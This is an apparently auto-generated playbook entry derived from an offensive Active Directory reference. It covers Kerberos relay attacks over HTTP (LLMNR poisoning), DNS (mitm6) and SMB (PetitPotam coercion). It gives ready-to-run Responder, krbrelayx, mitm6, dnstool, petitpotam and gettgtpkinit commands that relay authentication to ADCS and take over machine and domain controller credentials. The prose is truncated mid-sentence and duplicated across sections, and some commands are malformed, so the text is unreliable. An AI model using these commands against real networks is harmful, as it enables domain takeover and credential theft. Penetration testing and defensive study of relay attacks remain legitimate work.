# Internal - Kerberos Relay

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B2AC866D041B102`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/internal-relay-kerberos.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-kerberos.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Requirements: Kerberos authentication for services without signing HTTP through multicast poisoning (LLMNR) An attacker sets up an LLMNR poisoner on the multicast range. An HTTP client on the multicast range fails to resolve a hostname. This can happen because of a typo in a browser, a misconfiguration, but this can also be triggered by an attacker via WebDav coercion. The LLMNR poisoner indicates that the hostname resolves to the attacker’s machine. In the LLMNR response, the answer name differs from the query and corresponds to an arbitrary relay target. The victim performs a request on the attacker web server, which requires Kerberos authentication. The victim asks for a ST with the SPN o

## Concept

Requirements: Kerberos authentication for services without signing HTTP through multicast poisoning (LLMNR) An attacker sets up an LLMNR poisoner on the multicast range. An HTTP client on the multicast range fails to resolve a hostname. This can happen because of a typo in a browser, a misconfiguration, but this can also be triggered by an attacker via WebDav coercion. The LLMNR poisoner indicates that the hostname resolves to the attacker’s machine. In the LLMNR response, the answer name differs from the query and corresponds to an arbitrary relay target. The victim performs a request on the attacker web server, which requires Kerberos authentication. The victim asks for a ST with the SPN o

## Objective

Reproduce the documented solution for Internal - Kerberos Relay and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Kerberos Relay over HTTP
- Kerberos Relay over DNS
- Kerberos Relay over SMB

## Tools

python, file, crackmapexec, responder

## Phases

### analysis: Kerberos Relay over HTTP

Requirements: Kerberos authentication for services without signing HTTP through multicast poisoning (LLMNR) An attacker sets up an LLMNR poisoner on the multicast range. An HTTP client on the multicast range fails to resolve a hostname. This can happen because of a typo in a browser, a misconfiguration, but this can also be triggered by an attacker via WebDav coercion. The LLMNR poisoner indicates that the hostname resolves to the attacker’s machine. In the LLMNR response, the answer name differ

```bash
python3 Responder.py -I eth0 -N 
sudo python3 krbrelayx.py --target 'http://./certsrv/' -ip  --adcs --template User -debug
```

### analysis: Kerberos Relay over DNS

Abuses the DNS Secure Dynamic Updates in Active Directory. dirkjanm/mitm6 dirkjanm/krbrelayx dirkjanm/PKINITtools Steps: The client queries for the Start Of Authority (SOA) record for it’s name, which indicates which server is authoritative for the domain the client is in. The server responds with the DNS server that is authorative, in this case the DC icorp-dc.internal.corp. The client attempts a dynamic update on the A record with their name in the zone internal.corp. This dynamic update is re

```bash
# Example - Relay to ADCS - ESC8
sudo krbrelayx.py --target http://adscert.internal.corp/certsrv/ -ip {target_ip} --victim icorp-w10.internal.corp --adcs --template Machine
sudo mitm6 --domain internal.corp --host-allowlist icorp-w10.internal.corp --relay adscert.internal.corp -v
python gettgtpkinit.py -pfx-base64 MIIRFQIBA..cut...lODSghScECP5hGFE3PXoz internal.corp/icorp-w10$ icorp-w10.ccache
```

### analysis: Kerberos Relay over SMB

Abuses the way SMB clients construct SPNs when asking for a ST. cube0x0/KrbRelay - Framework for Kerberos relaying. decoder-it/KrbRelayEx-RPC - Kerberos Relay and Forwarder for (Fake) RPC/DCOM MiTM Server.

```bash
dnstool.py -u "DOMAIN.LOCAL\\user" -p "pass" -r "pki1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" -d "{target_ip}" --action add "{target_ip}" --tcp
petitpotam.py -u 'user' -p 'pass' -d DOMAIN.LOCAL 'pki1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA' dc.domain.local
krbrelayx.py -t 'http://pki.domain.local/certsrv/certfnsh.asp' --adcs --template DomainController -v 'DC$'
gettgtpkinit.py -cert-pfx 'DC$.pfx' 'DOMAIN.LOCAL/DC$' DC.ccache
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/internal-relay-kerberos.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-kerberos.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
